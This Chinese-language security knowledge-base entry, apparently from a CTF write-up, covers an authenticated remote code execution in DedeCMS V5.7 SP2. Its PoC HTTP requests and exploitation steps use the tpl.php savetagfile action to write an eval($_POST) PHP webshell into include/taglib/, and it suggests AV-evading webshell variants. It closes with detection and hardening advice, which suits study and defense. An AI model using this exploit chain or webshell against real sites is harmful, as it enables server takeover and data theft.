---
id: web-php-rce-dedecms-tpl-savetagfile-write-taglib-php
title: DedeCMS V5.7 SP2 后台模板标签保存写文件 RCE：登录后台（弱口令）后从 tpl.php?action=upload 页取 token，再请求 tpl.php?filename=x.lib.php&action=savetagfile&content=<?php ... ?>&token=... 写入 include/taglib/x.lib.php，访问即执行
type: scenario
domain: web
path: web/php/rce
technique: dedecms-tpl-savetagfile-write-taglib-php
affected_versions: DedeCMS V5.7 SP2
tags:
- dedecms
- php
- cms
- rce
- file-write
- admin
- csrf-token
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1401
  verified_at: '2026-12-20T01:32:34+08:00'
  notes: 已对照原文（弱口令→upload 页取 token→savetagfile 写 include/taglib→访问）核对；affected_versions 取原文 DedeCMS V5.7 SP2；未复现。
url: /docs/web/php/rce/web-php-rce-dedecms-tpl-savetagfile-write-taglib-php/
draft: false
kb_aliases:
- DedeCMS 5.7 SP2 后台代码执行
- tpl.php savetagfile 写文件
- dede tpl.php action=upload 取 token
- include/taglib lib.php getshell
- DedeCMS 后台弱口令 getshell
---

## 一句话结论

DedeCMS V5.7 SP2 的后台模板标签保存功能（`/dede/tpl.php` 的 `action=savetagfile`）可把 `content` 参数原样写进 `include/taglib/<filename>`：先以弱口令（原题 `admin` 弱密码）登录后台，访问 `/dede/tpl.php?action=upload` 从页面源码的隐藏域取 `token`，再请求 `/dede/tpl.php?filename=<name>.lib.php&action=savetagfile&content=<?php ... ?>&token=<token>`，就在 web 可访问的 `include/taglib/<name>.lib.php` 落下一个 PHP 文件——直接访问该 URL 即由 PHP 解析执行，等于后台 getshell。

## 原理

- **后台模板标签文件保存点**：`tpl.php` 是 DedeCMS 后台的模板管理入口，`savetagfile` 动作把请求的 `content` 写入 `include/taglib/` 下由 `filename` 指定的文件；`filename` 未限制扩展名/路径，可写成 `x.lib.php` 落在 Web 根内，浏览器访问该文件即被 PHP 执行。
- **CSRF token 从哪里拿**：后台表单带 CSRF token，`tpl.php?action=upload` 页面源码里有隐藏域 `<input name='token' type='hidden' value='<32位token>' />`，先取到它再发写文件请求即可通过校验。
- **前置是后台会话**：请求要用已登录管理员的会话 Cookie；原题是 `admin` 弱口令直接进后台，再由上述两步写文件。
- **利用链**：弱口令进后台 → 访问 `tpl.php?action=upload` 取 token → 带 token 请求 `savetagfile` 把 `<?php eval($_POST[...]);?>` 写进 `include/taglib/<name>.lib.php` → 访问 `/include/taglib/<name>.lib.php` 连小马读 flag。
- **边界**：需要后台权限（弱口令或其他手段拿到后台会话）；需要拿到当前会话对应的 token；若服务器禁止 `include/taglib` 下 PHP 执行、目录不可写或版本已修复，则链不成立。

## 触发条件

- 目标是 DedeCMS V5.7 SP2，后台 `/dede/` 可登录（原题 `admin` 弱口令）；
- 已取得后台会话 Cookie，且 `/dede/tpl.php?action=upload` 可访问并返回带 `token` 隐藏域的页面；
- 目标没有禁止 `include/taglib` 目录写/执行 PHP。

## 利用步骤

1. 用 `admin` 弱口令登录 DedeCMS 后台，拿到后台会话 Cookie。
2. 访问 `/dede/tpl.php?action=upload`，在响应页面源码中找到 `<input name='token' type='hidden' value='...' />`，记下 token。
3. 构造并发送 `GET /dede/tpl.php?filename=<name>.lib.php&action=savetagfile&content=<URL 编码的 PHP 代码>&token=<token>`，携带后台 Cookie，把一句话/小马写入 `include/taglib/<name>.lib.php`。
4. 访问 `/include/taglib/<name>.lib.php` 即执行该 PHP，连接小马读取 flag。

## PoC

```http
# 1) 登录后台后，进入模板上传页取 token（页面源码里有 <input name='token' type='hidden' value='...'>）
GET /dede/tpl.php?action=upload HTTP/1.1
Host: <target>
Cookie: <后台会话 Cookie>

# 2) 用页面里的 token 调用 savetagfile 写文件；content 为 URL 编码后的 PHP 代码
GET /dede/tpl.php?filename=moonsec.lib.php&action=savetagfile&content=%3C%3Fphp%20%40eval(%24_POST%5B'moons'%5D)%3B%3F%3E&token=<token> HTTP/1.1
Host: <target>
Cookie: <后台会话 Cookie>

# 3) 访问写入的标签库文件，PHP 代码即被执行
GET /include/taglib/moonsec.lib.php HTTP/1.1
Host: <target>
```

说明：`filename` 填 `<任意名>.lib.php`，写入位置为 `include/taglib/`；`content` 换成实际的一句话/小马并做 URL 编码；`<token>` 必须与当前会话一致。

## 变体与关联

- **同 CMS 其它后台 getshell 面**：[[web-php-rce-dedecms-single-page-filename-php-template-compile]]（单页文档 filename 写 .php）、[[web-php-rce-dedecms-backend-template-runphp-eval-webshell]]（模板 runphp eval）、[[web-php-rce-dedecms-template-tag-source-substr-replace-waf-bypass]]（模板标签源码 substr_replace 绕过）、[[web-php-rce-dedecms-filemanage-htm-extension-blacklist-template-include]]（文件管理写 .htm 模板）。
- **关联**：[[web-generic-file-upload-dedecms-template-rename-php-waf-fileread]]、[[web-php-rce-dedecms-581-flink-showmsg-referer-ssti-doublequote-bypass]] 等其它 DedeCMS 后台入口。
- **变体**：`filename` 用不同名字/子目录（按目录可写性）；content 换成免杀小马；token 用抓包从已见过的 `action=upload`/其它后台页面中复用。
- **边界**：需后台会话 + 有效 token；目录禁执行/已修复或非 V5.7 SP2 时失效；后台弱口令是最常见入口，也可能通过其它后台漏洞先拿会话。

## 检测与防御

- **入口收敛**：后台强制强口令与登录失败锁定，限制 `/dede/` 来源 IP/MFA；及时升级 DedeCMS 并打补丁。
- **文件与配置**：`include/taglib` 目录禁止 PHP 执行（或设只读）；开启完整性监控，对 `include/taglib/*.php` 新增/变更告警。
- **检测**：Web 日志关注 `/dede/tpl.php` 带 `action=savetagfile` 或 `filename=*.php` 的请求、`action=upload` 后紧跟写文件请求的短时间序列；访问 `/include/taglib/*.lib.php` 的异常来源 IP；后台登录成功的异常时间段。
- **响应**：隔离被写入的 php 文件、重置管理员口令与后台会话、排查 webshell 与横移痕迹。
